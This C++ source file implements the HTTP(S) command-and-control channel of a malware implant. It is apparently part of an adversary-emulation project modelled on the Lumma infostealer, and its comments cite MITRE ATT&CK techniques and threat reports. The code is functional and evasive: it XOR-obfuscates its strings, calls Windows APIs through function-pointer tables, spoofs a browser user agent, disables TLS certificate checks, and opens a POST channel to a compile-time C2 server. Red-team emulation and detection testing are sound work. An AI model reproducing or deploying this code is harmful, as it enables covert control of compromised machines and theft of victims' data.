/*
 * This file implements functionality for HTTP(S) C2 comms
 */

#include "comms.hpp"
#include "util.hpp"

#ifndef SERVER
#error "comms.cpp must have SERVER set at compile time"
#endif

#ifndef PORT
#error "comms.cpp must have PORT set at compile time"
#endif

#ifndef HTTPS_ENABLED
#error "comms.cpp must have HTTPS_ENABLED set at compile time"
#endif

/*
 * PerformHttpPost:
 *      About:
 *          Performs an HTTP(S) POST request to the /api URI for the C2 server.
 *      Result:
 *          ERROR_SUCCESS on success, otherwise error code.
 *          Stores response in ctx->resp_buf and response size (in bytes) in ctx->last_resp_len
 *      MITRE ATT&CK Techniques:
 *          T1071.001: Application Layer Protocol: Web Protocols
 *          T1573.002: Encrypted Channel: Asymmetric Cryptography
 *      CTI:
 *          https://www.fortinet.com/blog/threat-research/lumma-variant-on-youtube
 *          https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/
 *          https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf
 *          https://www.trellix.com/blogs/research/a-deep-dive-into-the-latest-version-of-lumma-infostealer/
 */
DWORD PerformHttpPost(comms_context* ctx, LPCWSTR headers, LPVOID body, DWORD body_len) {
    DWORD result = ERROR_SUCCESS;
    AesLogger::LogDebug(ctx->log_ctx, XOR_LIT("Performing POST request."));
    HINTERNET h_request = ctx->fp->fp_WinHttpOpenRequest(
        ctx->h_connect,
        XOR_WIDE_LIT(L"POST"),
        XOR_WIDE_LIT(L"/api"), // https://www.trellix.com/en-au/blogs/research/lumma-stealer-analysis/
        NULL,
        WINHTTP_NO_REFERER,
        WINHTTP_DEFAULT_ACCEPT_TYPES,
        ctx->use_https ? WINHTTP_FLAG_SECURE : 0
    );

    if (h_request == NULL) {
        result = ctx->fp->fp_GetLastError();
        AesLogger::LogError(ctx->log_ctx, XOR_LIT("performHttpPost failure. WinHttpOpenRequest failed with error code %d."), result);
        return result;
    }

    // Ignore SSL cert checks
    if (ctx->use_https) {
        DWORD sec_flags = 0;
        DWORD flag_size = sizeof(sec_flags);
        if (!ctx->fp->fp_WinHttpQueryOption(h_request, WINHTTP_OPTION_SECURITY_FLAGS, &sec_flags, &flag_size)) {
            result = ctx->fp->fp_GetLastError();
            AesLogger::LogError(ctx->log_ctx, XOR_LIT("performHttpPost failure. WinHttpQueryOption failed with error code %d."), result);
            return result;
        }
        sec_flags |= (SECURITY_FLAG_IGNORE_CERT_CN_INVALID | SECURITY_FLAG_IGNORE_CERT_DATE_INVALID | SECURITY_FLAG_IGNORE_UNKNOWN_CA);
        if (!ctx->fp->fp_WinHttpSetOption(h_request, WINHTTP_OPTION_SECURITY_FLAGS, &sec_flags, sizeof(sec_flags))) {
            result = ctx->fp->fp_GetLastError();
            AesLogger::LogError(ctx->log_ctx, XOR_LIT("performHttpPost failure. WinHttpSetOption failed with error code %d."), result);
            return result;
        }
        AesLogger::LogInfo(ctx->log_ctx, XOR_LIT("performHttpPost: disabled cert checks."));
    }

    do {
        if (!ctx->fp->fp_WinHttpAddRequestHeaders(
            h_request,
            headers,
            -1L,
            WINHTTP_ADDREQ_FLAG_ADD
        )) {
            result = ctx->fp->fp_GetLastError();
            AesLogger::LogError(ctx->log_ctx, XOR_LIT("performHttpPost failure. WinHttpAddRequestHeaders failed with error code %d."), result);
            break;
        }

        // Send request
        if (!ctx->fp->fp_WinHttpSendRequest(
            h_request,
            WINHTTP_NO_ADDITIONAL_HEADERS,
            0,
            body,
            body_len,
            body_len,
            NULL
        )) {
            result = ctx->fp->fp_GetLastError();
            AesLogger::LogError(ctx->log_ctx, XOR_LIT("performHttpPost failure. WinHttpSendRequest failed with error code %d."), result);
            break;
        }

        if (!ctx->fp->fp_WinHttpReceiveResponse(h_request, NULL)) {
            result = ctx->fp->fp_GetLastError();
            AesLogger::LogError(ctx->log_ctx, XOR_LIT("performHttpPost failure. WinHttpReceiveResponse failed with error code %d."), result);
            break;
        }

        // Check for successful status
        DWORD status_code;
        DWORD status_size = sizeof(DWORD);
        if (!ctx->fp->fp_WinHttpQueryHeaders(
            h_request,
            WINHTTP_QUERY_FLAG_NUMBER | WINHTTP_QUERY_STATUS_CODE,
            WINHTTP_HEADER_NAME_BY_INDEX,
            &status_code,
            &status_size,
            WINHTTP_NO_HEADER_INDEX
        )) {
            result = ctx->fp->fp_GetLastError();
            AesLogger::LogError(ctx->log_ctx, XOR_LIT("performHttpPost failure. WinHttpQueryHeaders failed with error code %d."), result);
            break;
        }

        if (status_code != HTTP_STATUS_OK) {
            result = COMMS_NON_SUCCESS_STATUS_CODE;
            AesLogger::LogError(ctx->log_ctx, XOR_LIT("performHttpPost failure. Received non-success HTTP status code %d."), status_code);
            break;
        }

        // Collect response data
        DWORD resp_size = 0;
        DWORD bytes_read = 0;
        DWORD total_read = 0;
        PBYTE buf = reinterpret_cast<PBYTE>(ctx->resp_buf);
        do {
            if (!ctx->fp->fp_WinHttpQueryDataAvailable(h_request, &resp_size)) {
                result = ctx->fp->fp_GetLastError();
                AesLogger::LogError(ctx->log_ctx, XOR_LIT("performHttpPost failure. WinHttpQueryDataAvailable failed with error code %d."), result);
                break;
            }

            if (resp_size) {
                if (!ctx->fp->fp_WinHttpReadData(
                    h_request,
                    reinterpret_cast<LPVOID>(buf + total_read),
                    resp_size,
                    &bytes_read
                )) {
                    result = ctx->fp->fp_GetLastError();
                    AesLogger::LogError(ctx->log_ctx, XOR_LIT("performHttpPost failure. WinHttpReadData failed with error code %d."), result);
                    break;
                }
                total_read += bytes_read;
            } else {
                AesLogger::LogDebug(ctx->log_ctx, XOR_LIT("Received response of %d bytes."), total_read);
                if (total_read < COMMS_RESP_BUF_SIZE) {
                    ctx->resp_buf[total_read] = '\0';
                }
                ctx->last_resp_len = total_read;
            }
        } while (resp_size > 0);
    } while (false);

    if (h_request != NULL) {
        ctx->fp->fp_WinHttpCloseHandle(h_request);
    }

    return result;
}

/*
 * InitializeComms:
 *      About:
 *          Initializes HTTP(S) communications channel with the C2 server.
 *          To tear down, call CommsCleanup with the same ctx parameter.
 *      Result:
 *          ERROR_SUCCESS on success, otherwise error code.
 *      MITRE ATT&CK Techniques:
 *          T1071.001: Application Layer Protocol: Web Protocols
 *          T1573.002: Encrypted Channel: Asymmetric Cryptography
 *      CTI:
 *          https://www.fortinet.com/blog/threat-research/lumma-variant-on-youtube
 *          https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/
 *          https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf
 *          https://www.trellix.com/blogs/research/a-deep-dive-into-the-latest-version-of-lumma-infostealer/
 */
DWORD InitializeComms(func_pointers* fp, comms_context* ctx) {
    ctx->fp = fp;
    ctx->use_https = HTTPS_ENABLED;
    DWORD result = ERROR_SUCCESS;

    ctx->h_heap = fp->fp_HeapCreate(0, COMMS_HEAP_SIZE, COMMS_HEAP_SIZE);
    if (ctx->h_heap == NULL) {
        result = fp->fp_GetLastError();
        AesLogger::LogError(ctx->log_ctx, XOR_LIT("InitializeComms failure. HeapCreate failed with error code %d."), result);
        return result;
    }

    ctx->resp_buf = reinterpret_cast<char*>(ctx->fp->fp_HeapAlloc(ctx->h_heap, HEAP_ZERO_MEMORY, COMMS_RESP_BUF_SIZE));
    if (ctx->resp_buf == NULL) {
        result = FAIL_HEAP_ALLOCATION;
        AesLogger::LogError(ctx->log_ctx, XOR_LIT("InitializeComms failure. HeapAlloc for resp buf failed."));
        return result;
    }

    ctx->post_buf = NULL;
    uint64_t buf = 0ull;
    uint64_t post_buf_size = COMMS_POST_DATA_BUF_SIZE;
    NTSTATUS n_result = ctx->fp->fp_ZwAllocateVirtualMemory(
        NtCurrentProcess(),
        &buf,
        0,
        &post_buf_size,
        MEM_RESERVE | MEM_COMMIT,
        PAGE_READWRITE
    );
    if (!NT_SUCCESS(n_result)) {
        result = ctx->fp->fp_RtlNtStatusToDosError(n_result);
        AesLogger::LogError(ctx->log_ctx, XOR_LIT("InitializeComms failure. ZwAllocateVirtualMemory for POST data buf failed: %d"), result);
        return result;
    } else {
        ctx->post_buf = reinterpret_cast<char*>(buf);
    }

    ctx->h_session = ctx->fp->fp_WinHttpOpen(
        XOR_WIDE_LIT(L"Mozilla/5.0 (Windows NT 11.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/134.0.6998.166 Safari/537.36"),
        WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY,
        WINHTTP_NO_PROXY_NAME,
        WINHTTP_NO_PROXY_BYPASS,
        0
    );

    if (ctx->h_session == NULL) {
        result = ctx->fp->fp_GetLastError();
        AesLogger::LogError(ctx->log_ctx, XOR_LIT("InitializeComms failure. WinHttpOpen failed with error code %d."), result);
        return result;
    }

    ctx->h_connect = ctx->fp->fp_WinHttpConnect(
        ctx->h_session,
        XOR_WIDE_LIT(WIDEN(SERVER)),
        PORT,
        0
    );

    if (ctx->h_connect == NULL) {
        result = ctx->fp->fp_GetLastError();
        AesLogger::LogError(ctx->log_ctx, XOR_LIT("InitializeComms failure. WinHttpConnect failed with error code %d."), result);
        return result;
    }

    return result;
}

/*
 * CommsCleanup:
 *      About:
 *          Cleans up the comms_context struct that was set up from a previous InitializeComms call.
 *      MITRE ATT&CK Techniques:
 *          T1071.001: Application Layer Protocol: Web Protocols
 *      CTI:
 *          https://www.fortinet.com/blog/threat-research/lumma-variant-on-youtube
 *          https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/
 *          https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf
 *          https://www.trellix.com/blogs/research/a-deep-dive-into-the-latest-version-of-lumma-infostealer/
 */
void CommsCleanup(comms_context* ctx) {
    DWORD result;

    // Close handles
    if (ctx->h_session) {
        if (!ctx->fp->fp_WinHttpCloseHandle(ctx->h_session)) {
            result = ctx->fp->fp_GetLastError();
            AesLogger::LogError(ctx->log_ctx, XOR_LIT("CommsCleanup failure. WinHttpCloseHandle for session handle failed: %d"), result);
        }
    }
    if (ctx->h_connect) {
        if (!ctx->fp->fp_WinHttpCloseHandle(ctx->h_connect)) {
            result = ctx->fp->fp_GetLastError();
            AesLogger::LogError(ctx->log_ctx, XOR_LIT("CommsCleanup failure. WinHttpCloseHandle for connect handle failed: %d"), result);
        }
    }

    // clean up heap
    if (ctx->resp_buf != NULL) {
        if (!ctx->fp->fp_HeapFree(ctx->h_heap, 0, ctx->resp_buf)) {
            result = ctx->fp->fp_GetLastError();
            AesLogger::LogError(ctx->log_ctx, XOR_LIT("CommsCleanup failure. HeapFree failed: %d"), result);
        } else {
            ctx->resp_buf = NULL;
        }
    }
    if (ctx->post_buf != NULL) {
        uint64_t free_size = 0;
        uint64_t buf = reinterpret_cast<uint64_t>(ctx->post_buf);
        NTSTATUS n_result = ctx->fp->fp_ZwFreeVirtualMemory(
            NtCurrentProcess(),
            &buf,
            &free_size,
            MEM_RELEASE
        );
        if (!NT_SUCCESS(n_result)) {
            result = ctx->fp->fp_RtlNtStatusToDosError(n_result);
            AesLogger::LogError(ctx->log_ctx, XOR_LIT("CommsCleanup failure. ZwFreeVirtualMemory for POST data buf failed: %d"), result);
        } else {
            ctx->post_buf = NULL;
        }
    }
    if (ctx->h_heap != NULL) {
        if (!ctx->fp->fp_HeapDestroy(ctx->h_heap)) {
            result = ctx->fp->fp_GetLastError();
            AesLogger::LogError(ctx->log_ctx, XOR_LIT("CommsCleanup failure. HeapDestroy failed: %d"), result);
        } else {
            ctx->h_heap = NULL;
        }
    }
}